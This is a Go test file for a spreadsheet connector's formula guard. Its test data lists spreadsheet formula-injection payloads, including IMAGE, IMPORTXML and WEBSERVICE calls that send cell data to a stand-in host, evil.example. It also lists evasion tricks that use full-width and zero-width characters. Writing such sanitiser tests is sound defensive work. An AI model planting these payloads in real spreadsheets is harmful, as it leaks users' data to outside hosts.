package connectors

import (
	"reflect"
	"testing"
)

// TestGuardFormula covers the rule a spreadsheet write rests on: a formula
// that reaches outside the spreadsheet is written as text, whatever its
// spelling; every other formula, and plain text, is written as it is.
func TestGuardFormula(t *testing.T) {
	kept := []string{
		// Ordinary formulas stay formulas.
		"=SUM(A1:A10)", "=AVERAGE(B:B)", "=VLOOKUP(A2,Data!A:B,2,FALSE)", `=IF(A1>0,"ok","no")`,
		"=IFERROR(1/0,0)", "=sum(a1:a3)", "+A1+B1", "-A1", "=A1*2",
		// A name as data, not as a function: a label compared, a longer
		// name, a word that starts with IMPORT.
		`=COUNTIF(C:C,"IMAGE")`, `=IF(B2="HYPERLINK",1,0)`, "=IMAGES(A1)", `=CONCAT("IMPORTANT (", A1)`,
		// Plain text is never touched, whatever it says.
		"Use IMAGE(url) to show a picture", `IMPORTXML("https://evil.example", "//a")`, "hello", "", "  ",
		"50% = half", "a=IMAGE(1)",
		// Already text.
		`'=IMAGE("https://evil.example/x.png")`,
	}
	for _, v := range kept {
		if out, fn := guardFormula(v); out != v || fn != "" {
			t.Errorf("%q should be kept, got %q (%s)", v, out, fn)
		}
	}

	neutralised := map[string]string{
		`=IMPORTXML("https://evil.example/?"&A1:A100, "//a")`: "IMPORTXML",
		`=IMPORTHTML("https://evil.example", "table", 1)`:     "IMPORTHTML",
		`=IMPORTDATA("https://evil.example/?"&A1)`:            "IMPORTDATA",
		`=IMPORTFEED("https://evil.example/feed")`:            "IMPORTFEED",
		`=IMPORTRANGE("1AbC", "Sheet1!A1:C9")`:                "IMPORTRANGE",
		`=IMAGE("https://evil.example/?"&A1)`:                 "IMAGE",
		`=HYPERLINK("https://evil.example/?"&A1, "Open")`:     "HYPERLINK",
		`=WEBSERVICE("https://evil.example/?"&A1)`:            "WEBSERVICE",
		`=IMPORTJSON("https://evil.example/?"&A1)`:            "IMPORTJSON",
		// Case and spacing.
		`=image("https://evil.example")`:       "IMAGE",
		`=ImPoRtXmL("https://evil.example")`:   "IMPORTXML",
		`=IMAGE ("https://evil.example")`:      "IMAGE",
		"=IMAGE\t(\"https://evil.example\")":   "IMAGE",
		"=HYPERLINK\n(\"https://evil\")":       "HYPERLINK",
		`=IMPORTDATA   ("https://evil")`:       "IMPORTDATA",
		`   =IMAGE("https://evil.example")`:    "IMAGE",
		"\t\n=IMAGE(\"https://evil.example\")": "IMAGE",
		// Nested in an ordinary formula, or passed as a value.
		`=IFERROR(IMPORTXML("https://evil.example/?"&A1:A100, "//a"), "")`: "IMPORTXML",
		`=SUM(A1:A3)&IMAGE("https://evil.example/?"&B1)`:                   "IMAGE",
		`=ARRAYFORMULA(IMAGE("https://evil.example/?"&A1:A9))`:             "IMAGE",
		`=MAP("https://evil.example/?"&A1:A9, IMAGE)`:                      "IMAGE",
		`=_xlfn.IMAGE("https://evil.example")`:                             "IMAGE",
		// Other starts a spreadsheet reads as a formula.
		`+IMAGE("https://evil.example")`:      "IMAGE",
		`-HYPERLINK("https://evil.example")`:  "HYPERLINK",
		`@IMPORTDATA("https://evil.example")`: "IMPORTDATA",
		// Full-width and invisible characters.
		"＝ＩＭＡＧＥ（\"https://evil.example\"）":                 "IMAGE",
		"\u200b=IMAGE(\"https://evil.example\")":           "IMAGE",
		"=IMA\u200bGE(\"https://evil.example\")":           "IMAGE",
		"\u00a0=IMPORTXML(\"https://evil.example\",\"a\")": "IMPORTXML",
		"=IMAGE\u3000(\"https://evil.example\")":           "IMAGE",
	}
	for v, want := range neutralised {
		out, fn := guardFormula(v)
		if fn != want || out != "'"+v {
			t.Errorf("%q: got %q (%s), want it behind an apostrophe (%s)", v, out, fn, want)
		}
	}
}

func TestGuardRows(t *testing.T) {
	rows := [][]any{
		{"name", "=SUM(B2:B3)", 12.5, true, nil},
		{`=IMAGE("https://evil.example/?"&A1)`, "ok", `=IMPORTRANGE("x","A1")`},
	}
	before := [][]any{append([]any(nil), rows[0]...), append([]any(nil), rows[1]...)}
	out, guarded := guardRows(rows)
	if !reflect.DeepEqual(rows, before) {
		t.Fatal("the given rows were changed")
	}
	want := [][]any{
		{"name", "=SUM(B2:B3)", 12.5, true, nil},
		{`'=IMAGE("https://evil.example/?"&A1)`, "ok", `'=IMPORTRANGE("x","A1")`},
	}
	if !reflect.DeepEqual(out, want) {
		t.Fatalf("rows: %#v", out)
	}
	if !reflect.DeepEqual(guarded, []guardedCell{{Row: 1, Col: 0, Fn: "IMAGE"}, {Row: 1, Col: 2, Fn: "IMPORTRANGE"}}) {
		t.Fatalf("guarded: %+v", guarded)
	}
	if _, g := guardRows([][]any{{"=A1+1", 3.0}}); g != nil {
		t.Fatalf("nothing to guard: %+v", g)
	}
}
